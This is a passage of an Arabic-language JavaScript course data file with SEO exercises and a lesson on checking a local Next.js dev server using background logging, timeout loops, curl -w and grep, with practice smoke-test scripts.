            { lvl: 'سريع', t: R`**مراجعة:** ابحث بـ [[site:]] على موقعك، وبعدين [[site:]] مع [[inurl:]] على فولدر، واكتب العدد التقريبي في كل واحد.`, done: R`الرقمين مكتوبين، وصفحة قديمة أو مش المفروض تتفهرس (staging أو admin) لو ظهرت متعلّم عليها.`, sol: R`~~~text مربع بحث جوجل
site:shop.example
site:shop.example inurl:blog
site:shop.example inurl:staging
~~~

1. اكتب كل سطر في جوجل، واكتب العدد التقريبي.
2. لو ظهرت صفحة [[staging]] أو [[admin]] أو قديمة، علّم عليها.

[[site:]] بيقصر النتايج على موقع، و [[inurl:]] على كلمة في الرابط. والعدد **تقريبي**، والرقم الدقيق في Search Console.

لو [[staging]] ظهرت، يبقى موقع التجارب مكشوف: حط login أو [[noindex]]. و [[robots.txt]] لوحده مش كفاية، لأنه بيمنع الزحف مش الفهرسة، والرابط ممكن يتفهرس من لينك خارجي.

الغلطة: تعمل [[Disallow]] لصفحة وتحط [[noindex]] فيها كمان. الـ crawler مش هيدخل فمش هيشوف الـ [[noindex]].

ده بحث على جوجل وموقعك، فمااتشغّلش هنا، والصيغة من وثائق Google Search:

~~~text الناتج (شكل الإجابة)
site:shop.example              حوالي 120 نتيجة
site:shop.example inurl:blog   حوالي 40 نتيجة
staging: مفيش      ← أو اسم الصفحة لو ظهرت
~~~` },
            { lvl: 'تطبيق', t: R`**Rich Results:** حط JSON-LD لـ [[Product]] أو [[Article]] في صفحة، واختبرها في Rich Results Test، وصلّح أي error أو warning.`, done: R`الاختبار بيقول إن الصفحة eligible من غير errors، وعارف تفرّق بين error بيمنع النتيجة و warning مش بيمنعها.`, sol: R`~~~html منتج
<script type="application/ld+json">
{
  "@context": "https://schema.org",
  "@type": "Product",
  "name": "كرواسون",
  "image": "https://shop.example/img/card.jpg",
  "offers": { "@type": "Offer", "price": "25", "priceCurrency": "EGP", "availability": "https://schema.org/InStock" }
}
$__lt/script>
~~~

1. حطه في [[<head>]] أو آخر الصفحة، وانشر.
2. افتح Rich Results Test، واكتب الرابط أو الصق الكود.
3. صلّح الأحمر، واقرا الأصفر.

**error** حقل مطلوب ناقص أو غلط، والنتيجة الغنية مش هتظهر. **warning** حقل اختياري ناقص، النتيجة بتظهر بس أضعف. مثال: [[offers]] أو [[review]] أو [[aggregateRating]] لازم واحد منهم، و [[description]] اختياري.

و [[price]] رقم من غير عملة، و [[priceCurrency]] كود [[EGP]]. ومتحطش تقييمات مش موجودة: ده مخالف لسياسة جوجل.

الغلطة: فاصلة زيادة في JSON. الأداة هتقول parsing error. واتأكد من الـ JSON الأول بـ [[JSON.parse]]، ده اللي اتشغّل هنا.

Rich Results Test خدمة جوجل وبتحتاج صفحة منشورة، فمااتشغّلتش. الحقول من وثائق Google Search Central:

~~~text الناتج (فحص الـ JSON محليًا)
JSON.parse ok   @type Product   offers.price 25
Rich Results Test هيقول على صفحتك: Product snippets detected، و 0 errors
~~~` },
            { lvl: 'تحدي', t: R`**قارن:** PageSpeed Insights على صفحتك: قسم بيانات المستخدمين الحقيقيين (CrUX) وقسم Lighthouse تحته. اكتب LCP و INP و CLS من الاتنين، وليه مختلفين.`, done: R`الأرقام مكتوبة (ولو الموقع جديد ومفيش CrUX كتبت كده)، وكاتب إن الأول p75 لزيارات حقيقية في ٢٨ يوم والتاني زيارة معملية واحدة (درس «Core Web Vitals (LCP/INP)»).`, sol: R`1. افتح [[pagespeed.web.dev]]، والصق رابط صفحتك، وAnalyze.
2. من قسم **Discover what your real users are experiencing** اكتب LCP و INP و CLS.
3. من قسم **Diagnose performance issues** تحت، اكتب LCP و CLS (و TBT بدل INP).

| | القسم الأول (CrUX) | القسم التاني (Lighthouse) |
|---|---|---|
| المصدر | زيارات حقيقية | زيارة معملية واحدة |
| المدة | ٢٨ يوم، p75 | لحظة القياس |
| الجهاز | أجهزة الزوار | موبايل متقلّد |
| INP | موجود | مش موجود |

ليه مختلفين: الأول مين زار فعلًا، بكاش وبأجهزتهم، والتاني زيارة باردة. فلو الأول وحش والتاني كويس، صدّق الأول. ولو الموقع جديد ومفيش زيارات كفاية، هيقولك No Data، وده عادي.

الغلطة: تعدّل النهارده وتستنى الأول يتغيّر بكرة. دي نافذة ٢٨ يوم، فبيتغيّر تدريجي.

PageSpeed Insights خدمة جوجل على موقعك، فالأرقام مش من هنا، والتعريفات من وثائق web.dev:

~~~text الناتج (شكل الإجابة)
CrUX:        LCP ...   INP ...   CLS ...   (أو No Data لموقع جديد)
Lighthouse:  LCP ...   TBT ...   CLS ...
السبب: الأول p75 لزيارات حقيقية في ٢٨ يوم، والتاني زيارة معملية واحدة.
~~~` },
          ],
        },
        {
          cmd: "التعديل وصل؟ curl و grep",
          title: "اتأكد إن التعديل وصل للسيرفر من غير متصفح: شغّل في الخلفية، استنى الجاهزية، و curl و grep",
          desc: R`بدل ما تفتح المتصفح بعد كل تعديل وتسأل «هو اتحدّث ولا ده كاش؟»، اسأل السيرفر نفسه: شغّل [[npm run dev > dev.log 2>&1 &]] (اللوج في ملف والترمنال فاضي)، واستنى لحد ما اللوج يقول [[Ready in]] **أو** خطأ (حلقة [[until grep -q ...]] بحد أقصى للوقت)، وبعدين [[curl -w]] يطبع الكود والوقت والحجم، و [[grep -oE]] يدوّر على النص أو اللون الجديد في الرد نفسه.

ولما الصفحة ترجع [[500]]: الإجابة في اللوج مش في المتصفح ([[grep -aiE "error|⨯" dev.log | tail -5]]). والفخاخ اللي اتقابلت: [[Ready in]] بيتطبع **قبل** ما الصفحة تتبني (أول طلب ممكن ياخد ثواني أو دقيقة)، والخطأ ساعات بيتكتب على stderr فلو مجمعتش [[2>&1]] مش هتشوفه، واللوج فيه ألوان فـ [[grep]] بيقول [[binary file matches]].`,
          example: R`# Linux and Mac (and Git Bash):
npm run dev > dev.log 2>&1 &
timeout 60 bash -c 'until grep -aqE "Ready in|Error|Another next dev" dev.log; do sleep 1; done'
curl -s -o /dev/null -w "HTTP: %{http_code}\nTIME: %{time_total}s\nSIZE: %{size_download}\n" http://localhost:3000/ar
curl -s http://localhost:3000/en | grep -oE "(We build|Services)" | sort -u
curl -s -o /dev/null -w "ROOT: %{http_code} -> %{redirect_url}\n" http://localhost:3000/
curl -sL -o /dev/null -w "FINAL: %{http_code} %{url_effective} redirects=%{num_redirects}\n" http://localhost:3000/
grep -aiE "error|⨯" dev.log | tail -5
sed -E 's/\x1b\[([0-9;]*)m//g' dev.log | tail -50
# Windows (PowerShell):
curl.exe -s -o NUL -w "HTTP: %{http_code}\nTIME: %{time_total}s\n" http://localhost:3000/ar
(curl.exe -s http://localhost:3000/en | Select-String -Pattern 'We build|Services' -AllMatches).Matches.Value | Sort-Object -Unique
Select-String -Path dev.log -Pattern 'Ready in|Error' -Quiet`,
          lines: [
            R`شغّل سيرفر الـ dev في الخلفية ([[&]] في الآخر)، وكل اللي بيطبعه يروح [[dev.log]]: [[>]] الطبيعي (stdout)، و [[2>&1]] الأخطاء (stderr) في نفس الملف. من غير [[2>&1]] الأخطاء بتضيع.`,
            R`استنى لحد ما اللوج فيه «جاهز» أو «خطأ». [[until ...; do sleep 1; done]] بيعيد كل ثانية لحد ما [[grep -q]] يلاقي (و [[-q]] من غير طباعة، و [[-a]] اعتبر الملف نص حتى لو فيه ألوان). و [[timeout 60]] بيقفل الحلقة بعد ٦٠ ثانية بدل ما تستنى للأبد.`,
            R`اطلب الصفحة ورمي الـ body ([[-o /dev/null]])، واطبع حاجات عن الطلب بـ [[-w]]: كود الحالة، والوقت الكلي بالثواني، وحجم اللي اتحمّل بالبايت. [[\n]] سطر جديد.`,
            R`هات الصفحة الإنجليزي ودوّر فيها على النصين. [[-o]] الجزء اللي طابق بس، و [[sort -u]] كل واحد مرة. لو النص الجديد ظهر، التعديل وصل للسيرفر.`,
            R`[[/]] بيحوّل؟ [[%{redirect_url}]] بيطبع المكان اللي السيرفر قال روح له، و curl **مش بيروح** (من غير [[-L]]). فبتشوف التحويل نفسه.`,
            R`نفس الطلب بس [[-L]] بيمشي ورا التحويلات. [[%{url_effective}]] آخر رابط وصل له، و [[%{num_redirects}]] عدد التحويلات في السكة.`,
            R`لما حاجة ترجع 500: آخر ٥ سطور فيها [[error]] أو علامة [[⨯]] (اللي Next بيحطها قبل الأخطاء). [[-i]] من غير فرق capital و small.`,
            R`اللوج فيه أكواد ألوان (حرف ESC وبعده رقم اللون وحرف m، زي اللي بيلوّن [[⨯]] بالأحمر). [[sed]] بيشيلها عشان يتقري ويتعمله [[grep]] عادي، و [[-E]] regex موسّع فالقوسين [[( )]] مجموعة، و [[tail -50]] آخر ٥٠ سطر. (في الشرح نفس الأمر من غير [[-E]] ومن غير القوسين، والاتنين طلّعوا نفس الناتج في GNU sed.)`,
            R`PowerShell: [[curl.exe]] (مش [[curl]] اللي ممكن يبقى alias لـ [[Invoke-WebRequest]] في 5.1)، و [[NUL]] هو [[/dev/null]] بتاع ويندوز.`,
            R`PowerShell: [[Select-String -AllMatches]] بيلاقي كل المرات في الرد، و [[.Matches.Value]] النصوص نفسها، و [[Sort-Object -Unique]] كل واحد مرة.`,
            R`PowerShell: هل اللوج فيه «جاهز» أو «خطأ»؟ [[-Quiet]] بيرجّع [[True]] أو [[False]] بس، فينفع في [[while]].`,
          ],
          try: R`على مشروع Next عندك: شغّل dev في الخلفية باللوج، واستنى بالحلقة، و [[curl -w]] على الصفحة الرئيسية مرتين ورا بعض وقارن [[TIME]]. وبعدين غيّر كلمة في الصفحة واثبت بـ [[curl | grep]] إنها وصلت. وبعدين اكسر الصفحة ([[throw new Error("test")]]) واقرا الخطأ من اللوج بـ [[grep]] من غير ما تفتح المتصفح.`,
          flag: "term",
          teach: R`## العَرَض

بعد كل تعديل بتفتح المتصفح وتعمل refresh وتبص. ولما مش بيظهر، مش عارف: التعديل موصلش؟ ولا السيرفر لسه بيبني؟ ولا المتصفح جايب نسخة قديمة؟ ولا الصفحة وقعت وانت شايف صفحة الخطأ بتاعة Next؟ الدرس ده بيشيل المتصفح من المعادلة: السيرفر نفسه هو اللي يجاوب.

---

## المعمل

مشروع Next 16.4.4: صفحة [[/[lang]]] بتعرض [[We build stores]] و [[Services]] بالإنجليزي و [[بنبني متاجر]] و [[خدماتنا]] بالعربي، و [[/]] بيحوّل لـ [[/ar]] من [[next.config.mjs]]:

~~~js next.config.mjs
export default {
  async redirects() { return [{ source: "/", destination: "/ar", permanent: false }]; },
};
~~~

واتجرّب في [[docker run node:22-slim]] (لينكس) وفي Git Bash و PowerShell 7.6 و 5.1 على ويندوز 11.

---

## ١. شغّل في الخلفية، واللوج في ملف

~~~bash
npm run dev > dev.log 2>&1 &
~~~

| الحتة | بتعمل إيه |
|---|---|
| [[> dev.log]] | اللي البرنامج بيطبعه عادي (stdout) يروح الملف بدل الشاشة |
| [[2>&1]] | الأخطاء (stderr، رقم 2) تروح لنفس مكان stdout (رقم 1) |
| [[&]] | شغّله في الخلفية وارجعلي الـ prompt على طول |

ليه [[2>&1]] مهمة بالذات؟ لأن Next بيكتب [[Ready in]] على stdout، وبعض الأخطاء على stderr. جربناها على ويندوز بـ [[Start-Process]] وكل واحد في ملف لوحده، والمشروع فيه سيرفر شغّال أصلًا:

~~~text dev2.log (stdout)
▲ Next.js 16.4.4 (Turbopack)
- Local:         http://localhost:4312
✓ Ready in 339ms
~~~

~~~text dev2.err (stderr)
⨯ Another next dev server is already running.
...
or run taskkill /PID 12120 /F to stop it and start a new one.
~~~

اللي بيبص على stdout بس شاف [[Ready in]] وكمّل، و [[curl]] رجّع [[000]] (مفيش سيرفر على 4312، اتقفل بعد الرسالة). نفس الملف = نفس الحكاية بالترتيب.

> وفي Next 16 فيه لوج تاني بيتكتب لوحده من غير ما تعمل حاجة: [[.next/dev/logs/next-development.log]]، كل سطر JSON فيه [[timestamp]] و [[source]] ([[Server]] أو [[Browser]]) و [[level]]. يعني [[grep '"level":"ERROR"' .next/dev/logs/next-development.log]] بيجيب الأخطاء، وأخطاء المتصفح (زي hydration) بتتسجّل هناك كمان بـ [[source":"Browser]].

---

## ٢. استنى الجاهزية، بحد أقصى

~~~bash
timeout 60 bash -c 'until grep -aqE "Ready in|Error|Another next dev" dev.log; do sleep 1; done'
~~~

- [[until COND; do ...; done]]: كرر لحد ما الشرط ينجح. والشرط هنا [[grep]] لقى واحدة من التلات كلمات.
- ليه [[Error]] و [[Another next dev]] مع [[Ready in]]؟ لأن لو السيرفر فشل، [[Ready in]] ممكن ميجيش أبدًا، فتستنى للأبد. استنى «جاهز **أو** فشل»، وبعدين افحص أنهي واحد.
- [[timeout 60]]: لو مفيش ولا واحدة خلال ٦٠ ثانية اقفل. جربناه على كلمة مش موجودة: خرج بعد ٥ ثواني ([[timeout 5]]) ورقم الخروج [[124]] (رقم [[timeout]] لما الوقت يخلص).
- [[-a]]: من غيرها [[grep]] على لوج Next طبع [[grep: /tmp/dev.log: binary file matches]] بدل السطر، لأن اللوج فيه أكواد ألوان فاتفهم ملف binary.

وفي PowerShell:

~~~powershell
$t = 0
while (-not (Select-String -Path dev.log -Pattern 'Ready in|Error' -Quiet -ErrorAction SilentlyContinue) -and $t -lt 60) { Start-Sleep 1; $t++ }
~~~

[[$t]] عدّاد بيمنع الانتظار للأبد. واشتغلت في 7.6 و 5.1.

والماك معندوش [[timeout]] من غير تسطيب (من وثائق macOS: بييجي مع [[brew install coreutils]] باسم [[gtimeout]]). الشكل اللي بيشتغل في أي bash من غير أدوات زيادة: عدّاد.

~~~bash
for i in $(seq 1 60); do grep -aqE "Ready in|Error" dev.log && break; sleep 1; done
~~~

[[seq 1 60]] بيطبع الأرقام من 1 لـ 60، والحلقة بتلف عليهم، و [[&& break]] بيخرج أول ما [[grep]] يلاقي. جربناه في الكونتينر على كلمة مش موجودة بـ [[seq 1 3]]: خلص بعد ٣ لفّات ([[i=3]]).

### فخ: [[Ready in]] مش معناها إن الصفحة جاهزة

~~~text dev.log (لينكس، أول تشغيل)
▲ Next.js 16.4.4 (Turbopack)
- Local:         http://localhost:3000
✓ Ready in 442ms
...
It looks like you're trying to use TypeScript but do not have the required package(s) installed.
Installing dependencies
...
 GET /ar 200 in 678ms (next.js: 542ms, application-code: 136ms)
~~~

~~~text curl -w (أول طلب)
HTTP: 200
TIME: 84.933839s
SIZE: 9547
~~~

[[Ready in 442ms]] = السيرفر بيسمع. الصفحة نفسها بتتبني مع **أول طلب**. وفي المرة دي Next لقى ملفات [[.tsx]] ومفيش [[typescript]] متسطب، فسطّبه بنفسه، والطلب الأول خد ٨٥ ثانية. التاني على نفس الصفحة: [[TIME: 0.045515s]]. فـ [[curl]] أول مرة محتاج [[--max-time]] كبير (أو اعمل طلب «تسخين» وتجاهل وقته).

---

## ٣. [[curl -w]]: الكود والوقت والحجم

~~~bash
curl -s -o /dev/null -w "HTTP: %{http_code}\nTIME: %{time_total}s\nSIZE: %{size_download}\n" http://localhost:3000/ar
~~~

~~~text الناتج (التاني)
HTTP: 200
TIME: 0.045515s
SIZE: 9547
~~~

| المتغير | معناه |
|---|---|
| [[%{http_code}]] | كود الرد. [[000]] = مفيش رد خالص (السيرفر مش شغّال أو البورت غلط) |
| [[%{time_total}]] | الطلب كله بالثواني |
| [[%{size_download}]] | حجم الـ body بالبايت. لو فجأة صغر جدًا (زي [[217]]) يبقى غالبًا ده سيرفر تاني أو صفحة خطأ |

وعلى ويندوز في PowerShell بـ [[curl.exe -s -o NUL -w ...]]: [[HTTP: 200]] و [[TIME: 0.045538s]] و [[SIZE: 13601]]. وعلى نفس الجهاز [[curl localhost:3000]] رجّع **217 بايت** من سيرفر تاني مش بتاعنا خالص كان ماسك 3000 (درس «dev server قديم و .next» في تاب Next).

---

## ٤. التعديل وصل؟ دوّر على النص نفسه

~~~bash
curl -s http://localhost:3000/en | grep -oE "(We build|Services)" | sort -u
~~~

~~~text الناتج
Services
We build
~~~

الاتنين موجودين في الـ HTML اللي السيرفر بعته. لو غيّرت [[We build]] لـ [[We craft]]، نفس الأمر بـ [[We craft]] لازم يلاقيها. ولو التعديل في الـ CSS، دوّر في ملف الـ CSS نفسه:

~~~bash
CSS_URL=$(curl -s http://localhost:3000/ar | grep -oE '/_next/static/chunks/[^"]+\.css' | head -1)
curl -s "http://localhost:3000$CSS_URL" | grep -oE "(6366f1|0ea5e9)" | sort -u
~~~

ولو عايز تستنى لحد ما الـ build يلقط التعديل (بعد الحفظ بثانية أو اتنين):

~~~bash
timeout 30 bash -c 'until curl -s "http://localhost:3000$0" | grep -q 0ea5e9; do sleep 1; done' "$CSS_URL" && echo arrived
~~~

([[$0]] جوه [[bash -c]] هو أول argument بعد النص: [[$CSS_URL]].)

وللإنتاج: بعد [[npm run build]] الـ CSS في [[.next/static/chunks/*.css]] باسم مبني على المحتوى:

~~~text grep -oE "0ea5e9|22c55e|6366f1" .next/static/chunks/*.css | sort | uniq -c
      1 0ea5e9
      1 22c55e
~~~

القديم ([[6366f1]]) مش موجود خالص في البناء الجديد.

---

## ٥. التحويلات: [[%{redirect_url}]] و [[-L]]

~~~text curl -s -o /dev/null -w "ROOT: %{http_code} -> %{redirect_url}\n" http://localhost:3000/
ROOT: 307 -> http://localhost:3000/ar
~~~

[[307]] = تحويل مؤقت ([[permanent: false]])، والمتصفح هيروح [[/ar]]. curl من غير [[-L]] وقف عند التحويل ووراك هو رايح فين.

~~~text curl -sL -o /dev/null -w "FINAL: ..." http://localhost:3000/
FINAL: 200 http://localhost:3000/ar redirects=1
~~~

[[-L]] مشي وراه: تحويل واحد ووصل لـ 200. لو [[redirects]] طلع رقم كبير أو curl قال [[Maximum (50) redirects followed]]، عندك loop.

وفي PowerShell 7: [[Invoke-WebRequest http://localhost:3000/ -MaximumRedirection 0 -SkipHttpErrorCheck]] و [[.StatusCode]] و [[.Headers.Location]] طلّعوا [[307 -> /ar]] (الـ Location هنا نسبي زي ما السيرفر بعته). و [[-SkipHttpErrorCheck]] مش موجود في 5.1، فهناك استخدم [[curl.exe]].

---

## ٦. الصفحة رجعت 500: اللوج هو اللي يقول

كسرنا الصفحة بـ [[throw new Error("missing dictionary: fr")]] لو اللغة [[fr]]:

~~~text curl -s -o /dev/null -w "HTTP: %{http_code}\n" http://localhost:3000/fr
HTTP: 500
~~~

~~~text grep -aiE "error|⨯" dev.log | tail -5
⨯ Error: missing dictionary: fr
> 3 |   if (lang === "fr") throw new Error("missing dictionary: fr");
~~~

ولو عايز السياق كله:

~~~text sed 's/\x1b\[[0-9;]*m//g' dev.log | tail -12
    at Home (app/[lang]/page.tsx:3:28)
  1 | export default async function Home({ params }: { params: Promise<{ lang: string }> }) {
  2 |   const { lang } = await params;
> 3 |   if (lang === "fr") throw new Error("missing dictionary: fr");
    |                            ^
...
  digest: '3587257851'
}
 GET /fr 500 in 88ms (next.js: 14ms, application-code: 74ms)
~~~

الملف والسطر والعمود ([[page.tsx:3:28]])، والسطر نفسه، و [[^]] تحت مكان الخطأ. و [[digest]] رقم بيظهر للمستخدم في الإنتاج بدل الرسالة (عشان متكشفش تفاصيل)، فلما حد يبعتلك الرقم ده تدوّر عليه في لوج السيرفر.

| الحتة في [[sed]] | معناها |
|---|---|
| [[\x1b]] | حرف ESC (رقمه 27) اللي بيبدأ بيه كود اللون |
| الباقي | قوس مربع مفتوح (عليه backslash عشان يتقري حرف عادي)، وبعده أرقام وفواصل منقوطة بأي عدد، وبعدين حرف [[m]]. زي كود الأحمر: 31 وبعدها m |
| [[s/.../ /g]] | استبدله بولا حاجة، كل مرة في السطر |

---

## البدايل وليه الطريقة دي

| البديل | امتى ينفع | ليه مش هو الأساس هنا |
|---|---|---|
| تفتح المتصفح | تشوف الشكل نفسه | الكاش والإضافات والتاب القديم بيدخلوا في الإجابة |
| [[sleep 10]] بدل الحلقة | سكربت سريع | يا كتير (وقت ضايع) يا قليل (أول build بطيء)، ومبيعرفش لو السيرفر وقع |
| تستنى البورت يفتح ([[nc -z]]) | سيرفر غير Next | البورت بيفتح قبل الصفحة ما تتبني، زي [[Ready in]] بالظبط |
| Playwright | تختبر سلوك وتفاعل | تقيل على سؤال «النص وصل؟» |

## الخلاصة

| السؤال | الأمر |
|---|---|
| شغّل واحفظ اللوج | [[npm run dev > dev.log 2>&1 &]] |
| استنى | [[timeout 60 bash -c 'until grep -aqE "Ready in\|Error" dev.log; do sleep 1; done']] |
| الصفحة شغّالة؟ | [[curl -s -o /dev/null -w "%{http_code}"]] |
| التعديل وصل؟ | [[curl -s URL \| grep -oE "النص"]] |
| بيحوّل لفين؟ | [[-w "%{redirect_url}"]]، و [[-L]] تمشي وراه |
| وقعت ليه؟ | [[grep -aiE "error\|⨯" dev.log \| tail -5]] |

> [[Ready in]] = السيرفر بيسمع، مش الصفحة جاهزة. والحكم النهائي [[curl]] على الصفحة نفسها.`,
          deep: {
            why: R`السؤال «التعديل وصل؟» محتاج إجابة من مصدر واحد مضمون. المتصفح مش مضمون (كاش، تاب قديم، سيرفر تاني، إضافات). [[curl]] بيكلّم السيرفر مباشرة، والأوامر نفسها تنفع في سكربت أو CI أو بعد deploy على سيرفر مفيهوش شاشة. وبتوفّر وقت: سطر واحد بدل ٣٠ ثانية تبص على صفحة.`,
            how: R`[[&]] بيشغّل البرنامج كـ job في الخلفية والـ shell بيكمّل. [[until]] بيشغّل الشرط، ولو رقم خروجه مش صفر بيشغّل الجسم ويرجع. [[grep -q]] بيخرج 0 لما يلاقي. [[timeout N cmd]] بيبعت SIGTERM بعد N ثانية ويرجّع 124. و [[curl -w]] بيطبع متغيرات بعد ما الطلب يخلص (فيه عشرات: [[time_connect]] و [[time_starttransfer]] و [[remote_ip]] وغيرهم في [[man curl]]). و Next dev بيبني كل route أول ما حد يطلبه، فأول طلب = build لـ route ده، والباقي من الكاش.`,
            when: R`بعد أي تعديل عايز تتأكد إنه وصل (نص، أو لون، أو redirect، أو header). وفي سكربت بيشغّل السيرفر ويختبره ويقفله (CI بسيط أو smoke test بعد النشر: نفس [[curl -w]] على الدومين الحقيقي). ولما الصفحة بتقع ومش عايز تفتح المتصفح على سيرفر بعيد.`,
            mistakes: R`[[> dev.log]] من غير [[2>&1]] فالأخطاء تضيع. حلقة [[until]] من غير [[timeout]] فتستنى للأبد لو السيرفر وقع. تستنى [[Ready in]] بس. [[grep]] من غير [[-a]] على لوج ملوّن. تتحكم على أول طلب ([[TIME]] كبير) إن الموقع بطيء. [[curl]] من غير [[-L]] وتستغرب إن الـ body فاضي (ده تحويل). وفي PowerShell 5.1 [[curl]] = [[Invoke-WebRequest]]، فاكتب [[curl.exe]].`
          },
          sol: R`أول [[curl -w]]: [[TIME]] كبير (أول build للـ route)، والتاني أقل من ثانية بكتير ([[0.04s]] في المعمل). بعد ما غيّرت الكلمة وحفظت: [[curl -s URL | grep -oE "الكلمة الجديدة"]] بيطبعها (ممكن تحتاج ثانية بعد الحفظ، ولو مطبعتش جرّب تاني أو استخدم حلقة [[until]]).

بعد [[throw new Error("test")]]: [[curl -w "%{http_code}"]] بيطبع [[500]]، و [[grep -aiE "error|⨯" dev.log | tail -5]] بيطبع [[⨯ Error: test]] والسطر اللي فيه الـ throw، وأمر [[sed]] اللي بيشيل الألوان (اللي في المثال) مع [[tail -20]] بيوري الملف ورقم السطر و [[GET /... 500 in ...]].`,
          practice: [
            { lvl: 'سريع', t: R`**اقرا وتوقّع:** من غير ما تشغّل: [[curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" http://localhost:3000/]] طبع [[307 http://localhost:3000/ar]]. إيه اللي هيطبعه نفس الأمر بـ [[-L]] و [[%{url_effective}]] بدل [[%{redirect_url}]]؟ اكتب توقعك وبعدين جرّب على أي موقع بيحوّل.`, done: R`توقعت [[200 http://localhost:3000/ar]] (أو اللي يقابلها في موقعك)، وطابق التشغيل، وتقدر تقول الفرق بين [[redirect_url]] و [[url_effective]] في جملة.`, sol: R`~~~bash
curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" http://localhost:3200/
curl -sL -o /dev/null -w "%{http_code} %{url_effective}\n" http://localhost:3200/
~~~

**التوقع:** [[200 http://localhost:3200/ar]].

من غير [[-L]] curl بيقف عند أول رد: الكود [[307]]، و [[%{redirect_url}]] بيقول **كان هيروح فين**. مع [[-L]] بيمشي ورا التحويل، فالكود بتاع آخر رد، و [[%{url_effective}]] هو **وصل فين فعلًا**.

الفرق في جملة: [[redirect_url]] الوجهة الجاية، و [[url_effective]] آخر رابط اتطلب.

الغلطة: تستخدم [[redirect_url]] مع [[-L]]. هيطلع فاضي، لأن آخر رد مش تحويل.

~~~text الناتج
307 http://localhost:3200/ar
200 http://localhost:3200/ar
~~~` },
            { lvl: 'تطبيق', t: R`**ابني:** [[smoke.sh]]: بيشغّل [[npm run dev]] في الخلفية باللوج، ويستنى بـ [[timeout]]، ويطلب ٣ صفحات ويطبع لكل واحدة الكود والوقت، ويطبع [[FAIL]] ويخرج بـ 1 لو أي واحدة مش 200، وفي الآخر يقفل السيرفر اللي شغّله هو بس ([[kill $PID]] بـ [[$!]]).`, done: R`على مشروع سليم بيطبع ٣ سطور [[200]] ويخرج 0، ولو كسرت صفحة بيطبع [[FAIL /اسم-الصفحة 500]] ويخرج 1، وبعد ما يخلص البورت فاضي.`, sol: R`~~~bash smoke.sh
#!/usr/bin/env bash
PORT=3100
PAGES="/ /menu /about"
npm run dev > dev.log 2>&1 &
PID=$!
stop() {
  if [ -r "/proc/$PID/winpid" ]; then
    taskkill //F //T //PID "$(cat /proc/$PID/winpid)" > /dev/null 2>&1   # Git Bash على ويندوز
  else
    kill "$PID" 2>/dev/null
  fi
}
trap stop EXIT

if ! timeout 60 bash -c 'until grep -aq "Ready in" dev.log; do sleep 1; done'; then
  echo "FAIL server not ready"; tail -5 dev.log; exit 1
fi
fail=0
for p in $PAGES; do
  out=$(curl -s -o /dev/null -m 60 -w '%{http_code} %{time_total}' "http://localhost:$PORT$p")
  code=$__{out%% *}
  if [ "$code" = 200 ]; then echo "$p $out"; else echo "FAIL $p $code"; fail=1; fi
done
exit $fail
~~~

- [[PID=$!]]: رقم آخر أمر اشتغل في الخلفية، فبتقفل اللي شغّلته انت بس، مش كل node.
- [[trap stop EXIT]]: السيرفر يتقفل في أي خروج، حتى لو حصل خطأ.
- [[timeout 60 bash -c 'until ...']]: انتظار بحد أقصى.
- [[-a]] مع [[grep]]: اللوج فيه ألوان، و [[grep]] ممكن يعتبره binary.
- [[$__{out%% *}]]: يشيل من أول مسافة لآخره، فيبقى الكود.
- [[fail=1]]: يكمّل باقي الصفحات، ويخرج بـ 1 في الآخر.

**فخ حقيقي وقعنا فيه:** أول نسخة كانت [[kill "$PID"]] بس. على Git Bash ده قفل [[npm]] وساب [[next dev]] شغال! والتشغيل اللي بعده قال [[EADDRINUSE]]. لأن [[$!]] هو الأب، والابن فضل. عشان كده [[taskkill //T]] بيقفل الشجرة كلها. و [[/proc/$PID/winpid]] موجود في Git Bash بس، وعلى لينكس [[kill]] العادي.

~~~text الناتج
/ 200 1.800975
/menu 200 0.227597
/about 200 0.189201
exit 0

لما صفحة وقعت:
/ 200 1.160360
FAIL /menu 500
/about 200 0.183522
exit 1
بعد الخروج: 0 عمليات node باقية
~~~` },
            { lvl: 'تطبيق', t: R`**صلّح:** السكربت ده اللي بيعلّق ساعات: [[npm run dev > dev.log & until grep -q "Ready in" dev.log; do sleep 1; done; curl -s localhost:3000 | grep -c "Hello"]]. فيه ٣ مشاكل على الأقل (الأخطاء رايحة فين، والانتظار للأبد، والألوان). اكتب النسخة المصلّحة واختبرها والسيرفر بيقع (مثلًا والبورت مشغول بـ [[-p]]).`, done: R`النسخة المصلّحة فيها [[2>&1]] و [[timeout]] و [[-a]] و [[Error]] في الشرط، ولما البورت مشغول بتخرج في أقل من دقيقة وبتطبع سطر [[EADDRINUSE]] من اللوج.`, sol: R`~~~bash fixed.sh
#!/usr/bin/env bash
npm run dev -- -p "$__{1:-3100}" > dev.log 2>&1 &
PID=$!
trap 'taskkill //F //T //PID "$(cat /proc/$PID/winpid 2>/dev/null)" > /dev/null 2>&1' EXIT   # لينكس: kill "$PID"
if ! timeout 60 bash -c 'until grep -aqE "Ready in|EADDRINUSE|[Ee]rror" dev.log; do sleep 1; done'; then
  echo "FAIL: no Ready line in 60s"; tail -5 dev.log; exit 1
fi
if grep -aqE "EADDRINUSE|[Ee]rror" dev.log; then
  echo "FAIL:"; grep -aE "EADDRINUSE|[Ee]rror" dev.log | head -3; exit 1
fi
curl -s -m 60 "localhost:$__{1:-3100}" | grep -c "Hello"
~~~

**المشاكل في السطر القديم:**

1. **الأخطاء رايحة فين:** [[> dev.log]] بيحفظ stdout بس. و [[EADDRINUSE]] على stderr، فمش في الملف. و [[2>&1]] بيضمهم.
2. **الانتظار للأبد:** لو السيرفر وقع، [[Ready in]] مش هتظهر، فالـ [[until]] يلف ساعات. و [[timeout 60]] بيحدّه.
3. **الألوان:** Next بيكتب ألوان وأكواد ANSI، و [[grep]] ممكن يقول [[Binary file matches]] فمش بيطلع، و [[-a]] بيعامله كنص.
4. **زيادة:** مفيش انتظار لحد ما ينجح أو يفشل، فلازم الشرط يشمل [[Error]]. ومفيش [[-m]] لـ [[curl]]، ومفيش قفل للسيرفر.

و [[-- -p 3101]] الـ [[--]] بتقول لـ npm: اللي بعدي لـ next، مش ليك.

الغلطة: تستنى [[Ready in]] لوحدها. Next ممكن يطبعها قبل [[EADDRINUSE]]، فالشرط لازم يشوف الاتنين.

~~~text الناتج (بورت 3101 مشغول)
FAIL:
Error: listen EADDRINUSE: address already in use :::3101
  code: 'EADDRINUSE',
exit 1 في 3 ثواني
~~~` },
